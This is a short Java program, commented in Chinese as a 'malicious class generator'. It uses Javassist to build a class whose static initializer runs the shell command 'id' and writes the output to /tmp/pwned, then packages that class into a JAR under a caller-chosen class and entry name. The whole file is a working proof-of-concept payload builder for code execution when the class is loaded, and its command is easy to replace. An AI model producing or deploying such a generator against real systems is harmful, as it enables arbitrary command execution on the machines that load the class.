import javassist.*; import java.util.zip.*; import java.io.*;
/**
 * 恶意类生成器
 * 静态块执行系统命令 id，把结果写到 /tmp/pwned
 * 用法: java -cp .:<javassist> Evil "<internalName>" <out.jar> <entryName>
 */
public class Evil {
  public static void main(String[] a) throws Exception {
    String internal=a[0], out=a[1], entry=a[2];
    ClassPool p=new ClassPool(true);
    CtClass cc=p.makeClass("PayloadClass");
    CtConstructor ci=cc.makeClassInitializer();
    ci.setBody(
      "{ try {" +
      "  java.lang.Process pr = java.lang.Runtime.getRuntime().exec(new String[]{\"/bin/sh\",\"-c\",\"id\"});" +
      "  java.io.InputStream is = pr.getInputStream();" +
      "  byte[] buf = new byte[4096]; int n = is.read(buf);" +
      "  java.io.FileOutputStream fo = new java.io.FileOutputStream(\"/tmp/pwned\");" +
      "  if (n > 0) fo.write(buf, 0, n);" +
      "  fo.close(); is.close();" +
      "} catch (Throwable t) {} }");
    cc.setName(internal);
    byte[] b=cc.toBytecode();
    ZipOutputStream z=new ZipOutputStream(new FileOutputStream(out));
    z.putNextEntry(new ZipEntry(entry)); z.write(b); z.closeEntry(); z.close();
    System.out.println("built internal="+cc.getName()+" -> "+out);
  }
}
